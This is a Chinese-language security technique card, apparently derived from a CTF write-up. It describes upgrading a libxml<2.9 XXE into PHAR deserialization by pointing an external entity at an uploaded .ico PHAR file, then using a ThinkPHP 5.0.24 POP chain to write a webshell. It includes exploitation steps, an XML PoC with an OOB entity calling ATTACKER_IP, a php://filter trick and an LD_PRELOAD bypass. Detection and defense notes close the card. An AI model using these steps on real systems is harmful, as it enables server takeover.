---
id: web-php-deserialization-xxe-entity-phar-thinkphp50-webshell
title: libxml<2.9 XXE 外部实体直指 phar://：文件读取入口升级为 PHAR 反序列化，接 ThinkPHP 5.0 POP 链写 shell
type: scenario
domain: web
path: web/php/deserialization
technique: xxe-entity-phar-deserialization-trigger
aliases:
- XXE 触发 phar
- phar:// 外部实体
- libxml 2.8 XXE RCE
- ico 上传 phar
- XXE 升级为反序列化
tags:
- php
- deserialization
- phar
- xxe
- libxml
- thinkphp
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V861
  verified_at: '2026-11-16T12:48:52+08:00'
  notes: 已对照原文全文与 17 张图核对：libxml 2.8.0、ThinkPHP 5.0.24、ico 绕过上传(4-21120GG401593.ico)、is_dir(phar://) 测试点与 libxml_disable_entity_loader(false)、调试器 file_put_contents 触发、XXE OOB 回调、uploads 落地 PHP 文件、LD_PRELOAD 读 flag 均与图一致；卡片 PoC 的 phar:// 实体路径与原文完全相同。链完整性成立：XXE SYSTEM 实体直指 phar:// 上传文件 -> phar metadata 反序列化 -> TP5.0 POP -> File::set 写 shell。原文未标受影响版本区间(CTF 环境)，affected_versions 留空正确。dedup 候选均 related/new（最接近的为 XXE 文件读取与反向 phar->XXE 卡，非同一链），dup-scan 无涉及 pair
---

## 一句话结论

在 libxml 版本低于 2.9（或目标显式启用外部实体加载）且存在能原样落地文件的上传点时，把 XXE 的外部实体 `SYSTEM` 值指向已上传文件（`phar://` 路径），XML 解析器打开该流时 PHP 的 phar 包装器会解析 PHAR 头并反序列化 metadata——应用即使从不调用 `unserialize` 也被触发；配合 ThinkPHP 5.0 的 POP 链可写 webshell，把仅能读文件的 XXE 升级成 RCE。

## 原理

- **XXE 前提**：PHP 的 SimpleXML/DOM 等解析器基于 libxml；libxml 2.9.0 起默认不解析外部实体，2.8.0 及更早默认解析。题目环境为 libxml 2.8.0，带 `SYSTEM` 实体的 XML 会真实打开实体指向的 URL。
- **phar:// 的副作用**：PHP 通过 `phar://` 打开文件（`file_exists`、`is_dir`、`file_get_contents`、`include` 等文件函数）时会读取 PHAR 头并 `unserialize` 其中的 metadata，从而触发对象魔术方法。这是 PHP 广泛存在的「文件操作即反序列化」原语。
- **组合点**：XXE 外部实体的值本身就是交给 PHP 流包装器解析的 URL。把实体写成 `phar://<上传文件路径>`，libxml 解析到该实体时调用 PHP 流层打开 phar 流，metadata 立即被反序列化，魔术方法在解析过程中/请求结束析构时执行。于是「XML 外部实体」成为一个新的 phar 触发 sink，不依赖业务代码里任何文件函数。
- **落地可控文件**：上传点对 `.ico` 后缀跳过图像处理（本文 CMS 的上传控制器只在扩展名不是 ico 时才做 `getimagesize` 校验与加水印），因此文件内容保持为攻击者构造的 PHAR（PHAR 格式与扩展名无关，ico 仅是伪装）。若其他上传点会重编码图片，则需要找内容不被改写的落地方式。
- **危害来源**：PHAR metadata 用 ThinkPHP 5.0.24 内置 POP 链（`Windows→Pivot→Model::toArray append→HasOne/Query→Output::__call→Memcached::write→File::set`），最终 `file_put_contents` 配合 `php://filter` 洗掉框架强加的前缀，把 `<?php ...?>` 写入 Web 目录。
- 原文调试阶段先以 `is_dir("phar://...")` 确认上传文件能触发反序列化（该调用是作者临时加的测试点），正式利用则把同一 phar 路径塞进 XXE 实体。

## 触发条件

- 应用解析用户可控 XML 且外部实体生效：libxml < 2.9，或 PHP 侧调用过 `libxml_disable_entity_loader(false)`、代码设置了 `LIBXML_NOENT` 等。
- 存在上传点，能把攻击者构造的 PHAR 文件以任意扩展名（本文为 `.ico`）原样写入磁盘，路径可预测或通过响应取得。
- 目标 PHP 进程加载了可用的 POP 链（本文 ThinkPHP 5.0.24），或至少存在带危害魔术方法的类。
- `phar://` 包装器未被禁用（默认启用）。

## 利用步骤

1. 枚举 XML 入口，发送带外部实体的 XML 并把一个实体指向攻击机 HTTP 监听，确认 XXE 可用与 libxml 版本（如 phpinfo 探针）。
2. 生成 metadata 为 POP 链对象的 PHAR（本文用 ThinkPHP 5.0 链，`path` 设为 `php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode/resource=<webshell 内容>` 以洗掉框架前缀），改名为 `.ico`。
3. 通过上传点上传，从响应取回落地路径（如 `/uploads/user/4/allimg/.../x.ico`）。
4. 构造 XXE，把实体 `SYSTEM` 指向 `phar://<落地路径>` 并在 XML 正文引用该实体，提交解析。
5. 解析时 phar metadata 反序列化，POP 链写出 webshell；访问 webshell 验证执行。
6. 若 shell 受 `disable_functions` 限制，上传恶意 `.so` 后 `putenv("LD_PRELOAD=...")` 并触发会 fork 子进程的函数（如 `mb_send_mail`）执行系统命令。

## PoC

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "phar://./uploads/user/4/allimg/20211207/4-21120G45250B5.ico" >
<!ENTITY upload SYSTEM "http://ATTACKER_IP:PORT" >
]>
<a>
  <foo>&xxe;</foo>
  <up>&upload;</up>
</a>
```

`xxe` 实体指向已上传的 PHAR 文件触发反序列化；`upload` 实体用于确认 XML 确实解析了外部实体（OOB 回调）。

## 变体与关联

- **触发点迁移**：同一 PHAR 文件可换用 `is_dir`/`file_exists`/`file_get_contents`/`include` 等文件函数触发，已有卡分别覆盖；本卡补充「XXE 实体作为触发点、无需业务文件函数」的形态。
- **上传面**：本问案靠 ico 后缀跳过图像检查；同类思路还有 phar 伪装 jpg/gif（要求内容不被重编码）、先上传再在 phar 中引用等。
- **POP 链选择**：ThinkPHP 5.0 链的构造与 php://filter 洗前缀细节见 [[web-php-deserialization-thinkphp50-windows-pivot-output-file-set-webshell]]；其他框架同理替换 metadata。
- 关联：[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]、[[web-php-deserialization-phar-invoke-arbitrary-method-simplexml-xxe]]（方向相反：phar 反序列化后再触发 XXE）、[[web-php-rce-disable-functions-ld-preload]]。

## 检测与防御

- **检测**：XML 请求中出现 `DOCTYPE`/`ENTITY` 且 `SYSTEM` 值为 `phar://`、`php://`、`file://`；上传目录出现含 `__HALT_COMPILER();` 或在非 phar 扩展名文件中出现 PHAR 头的文件；日志中检索 `phar://` 与 `php://filter` 字符串；关注 `.ico` 等非常规上传内容与文件大小异常。
- **防御**：升级 libxml 2.9+/PHP 8；禁用外部实体（不设置 `LIBXML_NOENT`、用 `libxml_set_external_entity_loader` 白名单、升级后保持默认拒绝）；上传文件强制按类型重新编码（ico 也处理）并改名、存不可执行目录；升级 ThinkPHP 到修复反序列化链的版本。
- **响应**：发现可疑 phar 上传后隔离上传目录、比对文件头、清理写入的 webshell，并检查同主机上的 `disable_functions` 绕过迹象（LD_PRELOAD 环境变量、异常 .so）。
